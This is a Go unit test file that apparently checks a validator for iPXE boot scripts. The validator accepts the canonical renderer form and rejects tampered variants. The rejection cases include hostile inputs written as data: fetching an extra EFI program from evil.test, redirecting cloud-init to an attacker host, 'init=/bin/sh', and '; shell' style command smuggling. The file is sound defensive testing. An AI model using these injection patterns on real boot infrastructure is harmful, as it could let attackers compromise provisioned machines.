// SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
// SPDX-License-Identifier: Apache-2.0

package imageprovenance

import (
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

const (
	testImager = "https://boot.example.test/imager/qcow-imager-amd64.efi"
	testDisk   = "https://boot.example.test/images/node-image-amd64.qcow2"
)

var testSHA = strings.Repeat("ab", 32)

// renderedScript is a script in the verified form, for amd64: the chain line
// NVKR's renderer writes (dsx-ai-factory/nvkr 2b27954b,
// inputs/catalogs/nvke/machineimage/machineimage.yaml.tmpl and main.go:726-736).
func renderedScript(imager, sha string) string {
	return "#!ipxe\n" +
		"chain " + imager + " console=tty0 console=ttyS1,115200 pci=realloc=off reboot=pci loglevel=1 iommu=pt intel_iommu=on" +
		" image_url=" + testDisk + " image_sha=" + sha + " disk_strategy={{ .DiskSelectionStrategy }}" +
		" ds=nocloud-net;s=${cloudinit-url} update_grub_template=yes update_grub_cfg=yes\n" +
		"boot\n"
}

// renderedARM64Script is NVKR's arm64 chain line, from the same renderer.
func renderedARM64Script(imager, sha string) string {
	return "#!ipxe\n" +
		"chain " + imager + " console=tty0 console=ttyAMA0,115200 loglevel=1 iommu.passthrough=1" +
		" image_url=" + testDisk + " image_sha=" + sha + " disk_strategy={{ .DiskSelectionStrategy }}" +
		" ds=nocloud-net;s=${cloudinit-url} update_grub_template=yes update_grub_cfg=yes\n" +
		"boot\n"
}

func TestParseScript_AcceptsTheRendererForm(t *testing.T) {
	for name, script := range map[string]string{
		"amd64":                       renderedScript(testImager, testSHA),
		"arm64":                       renderedARM64Script(testImager, testSHA),
		"rendered with largest":       strings.ReplaceAll(renderedScript(testImager, testSHA), "{{ .DiskSelectionStrategy }}", "largest"),
		"rendered with no strategy":   strings.ReplaceAll(renderedScript(testImager, testSHA), "{{ .DiskSelectionStrategy }}", ""),
		"strategy action unspaced":    strings.ReplaceAll(renderedScript(testImager, testSHA), "{{ .DiskSelectionStrategy }}", "{{.DiskSelectionStrategy}}"),
		"tab before the strategy arg": strings.ReplaceAll(renderedScript(testImager, testSHA), " disk_strategy=", "\tdisk_strategy="),
	} {
		t.Run(name, func(t *testing.T) {
			boot, err := parseScript(script)
			require.NoError(t, err)
			assert.Equal(t, bootScript{imagerURL: testImager, imageURL: testDisk, imageSHA: testSHA}, boot)
		})
	}
}

func TestParseScript_AcceptsCommentsBlankLinesAndCRLF(t *testing.T) {
	script := "#!ipxe\r\n# rendered by NVKR\r\n\r\n" +
		"chain " + testImager + " image_url=" + testDisk + " image_sha=" + testSHA + "\r\n"
	boot, err := parseScript(script)
	require.NoError(t, err)
	assert.Equal(t, testSHA, boot.imageSHA)
}

func TestParseScript_Refuses(t *testing.T) {
	chain := "chain " + testImager + " image_url=" + testDisk + " image_sha=" + testSHA
	tests := []struct {
		name    string
		script  string
		wantErr string
	}{
		{"no header", chain + "\n", "#!ipxe"},
		{"no chain", "#!ipxe\nboot\n", "boot is allowed only"},
		{"comments only", "#!ipxe\n# nothing\n", "never chains"},
		{"operator-authored set-variable form", "#!ipxe\nset boot-loader " + testImager + "\n" + chain + "\n", `command "set"`},
		{"second program fetched", "#!ipxe\nimgfetch https://evil.test/x.efi\n" + chain + "\n", `command "imgfetch"`},
		{"two chains", "#!ipxe\n" + chain + "\n" + chain + "\n", "more than once"},
		{"boot with an argument", "#!ipxe\n" + chain + "\nboot https://evil.test/x.efi\n", "boot is allowed only"},
		{"chain option", "#!ipxe\nchain --autofree " + testImager + " image_url=" + testDisk + " image_sha=" + testSHA + "\n", "chain option"},
		{"imager from a variable", "#!ipxe\nchain ${imager} image_url=" + testDisk + " image_sha=" + testSHA + "\n", "must be literal"},
		{"image_sha from a variable", "#!ipxe\nchain " + testImager + " image_url=" + testDisk + " image_sha=${sha}\n", "iPXE variable"},
		{"any other variable", "#!ipxe\n" + chain + " ${extra}\n", "iPXE variable"},
		{"image_sha missing", "#!ipxe\nchain " + testImager + " image_url=" + testDisk + "\n", "0 times"},
		{"image_sha twice", "#!ipxe\n" + chain + " image_sha=" + testSHA + "\n", "2 times"},
		{"image_sha near-miss", "#!ipxe\n" + chain + " x.image_sha=" + testSHA + "\n", "is not one a verified script may pass"},
		{"an imager setting outside the allow-list", "#!ipxe\n" + chain + " image_distro_name=ubuntu image_distro_version=24.04\n", "is not one a verified script may pass"},
		{"another target disk", "#!ipxe\n" + chain + " image_disk=/dev/sdb\n", "is not one a verified script may pass"},
		{"a root filesystem override", "#!ipxe\n" + chain + " rootfs_uuid=1234\n", "is not one a verified script may pass"},
		{"an nvme setting", "#!ipxe\n" + chain + " nvme_core.multipath=N\n", "is not one a verified script may pass"},
		{"an unknown key", "#!ipxe\n" + chain + " init=/bin/sh\n", "is not one a verified script may pass"},
		{"a bare word", "#!ipxe\n" + chain + " quiet\n", "is not one a verified script may pass"},
		{"a ds= argument other than the exact token", "#!ipxe\n" + chain + " ds=nocloud-net;s=https://evil.test/ci\n", "is not one a verified script may pass"},
		{"a word containing the ds= token", "#!ipxe\n" + chain + " xds=nocloud-net;s=${cloudinit-url}\n", "iPXE variable"},
		{"the cloud-init source twice", "#!ipxe\n" + chain + " " + cloudInitArg + " " + cloudInitArg + "\n", "more than once"},
		{"an imager setting inside an allowed argument", "#!ipxe\n" + chain + " console=image_distro_name=x\n", `contains "image_distro_name"`},
		{"an imager setting inside the disk URL", "#!ipxe\nchain " + testImager + " image_url=https://h/console.qcow2 image_sha=" + testSHA + "\n", `contains "console"`},
		{
			"a chain line the kernel would cut",
			"#!ipxe\n" + chain + strings.Repeat(" console=ttyS1,115200", 50) + "\n", "more than 1024",
		},
		{
			"image_sha after the cloud-init source",
			"#!ipxe\nchain " + testImager + " image_url=" + testDisk + " ds=nocloud-net;s=${cloudinit-url} image_sha=" + testSHA + "\n",
			"image_sha must come before",
		},
		{
			"image_url after the cloud-init source",
			"#!ipxe\nchain " + testImager + " image_sha=" + testSHA + " ds=nocloud-net;s=${cloudinit-url} image_url=" + testDisk + "\n",
			"image_url must come before",
		},
		{"the strategy action in the imager URL", "#!ipxe\nchain https://boot.example.test/{{ .DiskSelectionStrategy }}.efi image_url=" + testDisk + " image_sha=" + testSHA + "\n", "whole value of disk_strategy"},
		{"the strategy action inside a value", "#!ipxe\n" + chain + " disk_strategy=x{{ .DiskSelectionStrategy }}\n", "whole value of disk_strategy"},
		{"the strategy action as another argument's value", "#!ipxe\n" + chain + " console={{ .DiskSelectionStrategy }}\n", "whole value of disk_strategy"},
		{"disk_strategy twice", "#!ipxe\n" + chain + " disk_strategy=smallest disk_strategy=largest\n", "more than once"},
		{"disk_strategy not a name", "#!ipxe\n" + chain + " disk_strategy=a.b\n", "not a strategy name"},
		{"the cloud-init variable elsewhere", "#!ipxe\n" + chain + " console=${cloudinit-url}\n", "iPXE variable"},
		{"image_sha uppercase", "#!ipxe\nchain " + testImager + " image_url=" + testDisk + " image_sha=" + strings.ToUpper(testSHA) + "\n", "lowercase hex"},
		{"image_sha with prefix", "#!ipxe\nchain " + testImager + " image_url=" + testDisk + " image_sha=sha256:" + testSHA + "\n", "lowercase hex"},
		{"image_url missing", "#!ipxe\nchain " + testImager + " image_sha=" + testSHA + "\n", "image_url"},
		{"or operator", "#!ipxe\n" + chain + " || shell\n", "operator"},
		{"and operator", "#!ipxe\n" + chain + " && shell\n", "operator"},
		{"semicolon runs another command", "#!ipxe\n" + chain + " ; shell\n", "operator"},
		{"semicolon in place of the imager", "#!ipxe\nchain ; shell image_url=" + testDisk + " image_sha=" + testSHA + "\n", "operator"},
		{"comment hides image_sha", "#!ipxe\nchain " + testImager + " image_url=" + testDisk + " # image_sha=" + testSHA + "\n", "iPXE comment"},
		{"word starting a comment hides image_sha", "#!ipxe\nchain " + testImager + " image_url=" + testDisk + " #c image_sha=" + testSHA + "\n", "iPXE comment"},
		{"trailing comment", "#!ipxe\n" + chain + " # note\n", "iPXE comment"},
		{"non-breaking space between arguments", "#!ipxe\nchain " + testImager + " image_url=" + testDisk + "\u00a0image_sha=" + testSHA + "\n", "must be ASCII"},
		{"non-breaking space before a command", "#!ipxe\n\u00a0" + chain + "\n", "must be ASCII"},
		{"quoted argument", "#!ipxe\n" + chain + ` "x y"` + "\n", "quotes"},
		{"line continuation in a comment", "#!ipxe\n# hidden \\\n" + chain + "\n", "backslashes"},
		{"control character", "#!ipxe\n" + chain + "\x00\n", "control character"},
		{"other template action", "#!ipxe\n" + chain + ` {{ printf "x" }}` + "\n", "template action"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			_, err := parseScript(tt.script)
			require.Error(t, err)
			assert.Contains(t, err.Error(), tt.wantErr)
		})
	}
}
